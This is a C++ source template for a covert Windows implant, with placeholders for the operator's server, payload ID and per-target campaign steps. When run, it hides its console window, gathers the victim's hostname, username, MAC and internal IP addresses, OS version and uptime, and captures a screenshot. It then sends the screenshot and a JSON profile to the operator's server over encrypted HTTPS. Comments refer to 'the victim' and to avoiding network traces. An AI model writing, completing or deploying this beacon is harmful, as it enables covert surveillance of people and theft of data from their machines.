#include <string>
#include <vector>
#include <fstream>
#include <algorithm>
#include <ctime>
#include <cstring>
#include <cstdlib>
#include <cstdint>

#ifdef _WIN32
    #include <winsock2.h>
    #include <windows.h>
    #include <iphlpapi.h>
    #include <ws2tcpip.h>
    #include <lmcons.h>
    #include <gdiplus.h>
    #include <bcrypt.h>
    #include <objidl.h>
    #include <array>
    #pragma comment(lib, "ws2_32.lib")
    #pragma comment(lib, "iphlpapi.lib")
    #pragma comment(lib, "gdiplus.lib")
    #pragma comment(lib, "bcrypt.lib")
    #pragma comment(lib, "ole32.lib")
    #pragma comment(linker, "/subsystem:\"windows\" /entry:\"mainCRTStartup\"")
    using namespace Gdiplus;
    using Gdiplus::Status;
    using Gdiplus::Ok;
#else
    #include <unistd.h>
    #include <sys/socket.h>
    #include <netinet/in.h>
    #include <arpa/inet.h>
    #include <netdb.h>
    #include <array>
#endif

std::string SERVER_IP = "{{SERVER_IP}}";
int SERVER_PORT = {{SERVER_PORT}};
// Identity variables must be read through beacon::slot_value(): two-phase
// campaign builds patch the slot bytes per target AFTER compilation, so the
// value's length is only knowable at runtime (a bare literal would get its
// length folded — or the whole literal eliminated — by the optimizer).
// Templates that use these tokens bare keep full per-target compiles.
std::string PAYLOAD_ID = beacon::slot_value("{{PAYLOAD_ID}}");
bool g_abort = false;
{{STEP_GLOBALS}}

// 无 ostringstream：实例化 sstream 会把 libstdc++ 的 locale/facet 机制静态链入
// （静态构建 +950KB）。纯 std::string 拼接语义等价。
std::string json_escape(const std::string& input) {
    std::string out;
    out.reserve(input.size() + 16);
    for (auto c : input) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if ('\x00' <= c && c <= '\x1f') {
                } else {
                    out += c;
                }
        }
    }
    return out;
}

// Wide → UTF-8: hostname/username come from the W APIs as UTF-16; the wire
// JSON is UTF-8, so every non-ASCII machine name must be converted here —
// the A variants return ANSI (GBK on zh-CN) bytes that would land in the
// JSON as mojibake.
#ifdef _WIN32
static std::string wide_to_utf8(const std::wstring& w) {
    if (w.empty()) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    std::string out(n > 0 ? n : 0, '\0');
    if (n > 0) WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), &out[0], n, nullptr, nullptr);
    return out;
}
#endif

std::string get_hostname() {
    std::string hostname = "Unknown";
#ifdef _WIN32
    wchar_t buffer[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buffer) / sizeof(buffer[0]);
    if (GetComputerNameW(buffer, &size)) {
        hostname = wide_to_utf8(std::wstring(buffer, size));
    }
#endif
    return hostname;
}

std::string get_username() {
#ifdef _WIN32
    wchar_t username[UNLEN + 1];
    DWORD username_len = UNLEN + 1;
    if (GetUserNameW(username, &username_len)) return wide_to_utf8(std::wstring(username, username_len - 1));
#endif
    return "Unknown";
}

std::string get_os_version() {
#ifdef _WIN32
    std::string version = "Windows";
    OSVERSIONINFOEXA osvi;
    ZeroMemory(&osvi, sizeof(OSVERSIONINFOEXA));
    osvi.dwOSVersionInfoSize = sizeof(OSVERSIONINFOEXA);

    typedef NTSTATUS(WINAPI *RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
    HMODULE hMod = GetModuleHandleW(L"ntdll.dll");
    if (hMod) {
        RtlGetVersionPtr RtlGetVersion = (RtlGetVersionPtr)GetProcAddress(hMod, "RtlGetVersion");
        if (RtlGetVersion) {
            RTL_OSVERSIONINFOW rovi = { 0 };
            rovi.dwOSVersionInfoSize = sizeof(rovi);
            if (RtlGetVersion(&rovi) == 0) {
                char buf[64];
                sprintf(buf, "Windows %lu.%lu Build %lu", rovi.dwMajorVersion, rovi.dwMinorVersion, rovi.dwBuildNumber);
                version = buf;
            }
        }
    }
    return version;
#endif
    return "Unknown";
}

std::string get_uptime() {
    long uptime_seconds = 0;
#ifdef _WIN32
    uptime_seconds = GetTickCount() / 1000;
#endif
    long days = uptime_seconds / 86400;
    long hours = (uptime_seconds % 86400) / 3600;
    long minutes = (uptime_seconds % 3600) / 60;
    char buf[64];
    sprintf(buf, "%ld days, %ldh %ldm", days, hours, minutes);
    return std::string(buf);
}

std::string get_network_info() {
    std::string info = "";
#ifdef _WIN32
    ULONG outBufLen = 15000;
    PIP_ADAPTER_INFO pAdapterInfo = (PIP_ADAPTER_INFO)malloc(outBufLen);

    if (pAdapterInfo == NULL) return "Alloc Error";

    if (GetAdaptersInfo(pAdapterInfo, &outBufLen) == ERROR_BUFFER_OVERFLOW) {
        free(pAdapterInfo);
        pAdapterInfo = (PIP_ADAPTER_INFO)malloc(outBufLen);
        if (pAdapterInfo == NULL) return "Alloc Error";
    }

    if (GetAdaptersInfo(pAdapterInfo, &outBufLen) == ERROR_SUCCESS) {
        PIP_ADAPTER_INFO pAdapter = pAdapterInfo;
        while (pAdapter) {
            std::string ip_list = "";
            IP_ADDR_STRING *pIpAddrString = &(pAdapter->IpAddressList);
            while (pIpAddrString) {
                std::string ip = pIpAddrString->IpAddress.String;
                if (ip != "0.0.0.0" && ip != "127.0.0.1") {
                    if (!ip_list.empty()) ip_list += ", ";
                    ip_list += ip;
                }
                pIpAddrString = pIpAddrString->Next;
            }

            if (!ip_list.empty()) {
                char mac_buf[18];
                sprintf(mac_buf, "%02X:%02X:%02X:%02X:%02X:%02X",
                    pAdapter->Address[0], pAdapter->Address[1],
                    pAdapter->Address[2], pAdapter->Address[3],
                    pAdapter->Address[4], pAdapter->Address[5]);

                if (!info.empty()) info += " | ";
                info += "[" + std::string(mac_buf) + "] " + ip_list;
            }
            pAdapter = pAdapter->Next;
        }
    }
    if (pAdapterInfo) free(pAdapterInfo);
#endif
    return info.empty() ? "No Active Network" : info;
}

{{STEP_FUNCTIONS}}

int main(int argc, char* argv[]) {
	{{STEP_INIT}}
	if (g_abort) return 0;

#ifdef _WIN32
    typedef BOOL (WINAPI *SetDPIAwareFunc)();
    HMODULE hUser32 = GetModuleHandleW(L"user32.dll");
    if (hUser32) {
        SetDPIAwareFunc pSetDPIAware = (SetDPIAwareFunc)GetProcAddress(hUser32, "SetProcessDPIAware");
        if (pSetDPIAware) pSetDPIAware();
    }
#endif

    std::string hostname = get_hostname();
    std::string username = get_username();
    std::string uptime = get_uptime();
    std::string net_info = get_network_info();
    std::string os_version = get_os_version();

    // Screenshot is captured and held in memory only — never written to disk.
    std::vector<uint8_t> screenshot_bytes = beacon::capture_screenshot();

    std::string first_mac = "Unknown";
    size_t mac_end = net_info.find("]");
    if (mac_end != std::string::npos) first_mac = net_info.substr(1, mac_end - 1);

    // File uploads and the JSON callback share one HTTPS endpoint (protocol v4).
    // The file name is generated locally so the callback JSON can reference it
    // without a server round-trip; the server stores it under
    // evidence/{category}/{payloadID}/{name}.
    std::string screenshot_filename = "";
    if (!screenshot_bytes.empty()) {
        screenshot_filename = "shot_" + beacon::random_hex(4) + ".jpg";
        beacon::send_file(screenshot_bytes, screenshot_filename, "截图", PAYLOAD_ID, SERVER_IP, SERVER_PORT);
    }

{{STEP_COLLECT}}

    std::string json = "{";
    json += "\"主机名\": \"" + json_escape(hostname) + "\",";
    json += "\"用户名\": \"" + json_escape(username) + "\",";
    json += "\"MAC地址\": \"" + json_escape(first_mac) + "\",";
    json += "\"内网IP\": \"" + json_escape(net_info) + "\",";
    // 公网IP is filled by the server from the connection's source address.
    // The client must not query third-party IP echo services: the request
    // leaves a plain-HTTP artifact on the network and leaks the victim to
    // the third party, for information the server already records.
    json += "\"公网IP\": \"\",";
    json += "\"系统版本\": \"" + json_escape(os_version) + "\",";
    json += "\"运行时间\": \"" + json_escape(uptime) + "\",";
    json += "\"截图路径\": \"\",";
    json += "\"截图文件\": \"" + json_escape(screenshot_filename) + "\",";
    json += "\"载荷ID\": \"" + json_escape(PAYLOAD_ID) + "\",";
    json += "\"目标标签\": \"" + json_escape(beacon::slot_value("{{TARGET_LABEL}}")) + "\"";
{{STEP_JSON_FIELDS}}
    json += "}";

#ifdef _WIN32
    // Encrypted callback (protocol v4, fire-and-forget, HTTPS POST):
    //   0x01 ‖ random nonce(32B hex) ‖ type(0x01) ‖ rsa_ct ‖ nonce ‖ len ‖ gcm_ct ‖ pad
    beacon::send_json(PAYLOAD_ID, json, SERVER_IP, SERVER_PORT);
    {{STEP_CLEANUP}}
    return 0;
#else
    // Non-Windows builds are development-only (the toolchain is MinGW); the
    // server accepts ONLY encrypted v4 frames, so there is nothing this
    // branch could send. It used to post the JSON in plaintext — dead on
    // arrival and a bad pattern to copy into a real template.
    (void)json;
    return 0;
#endif
}
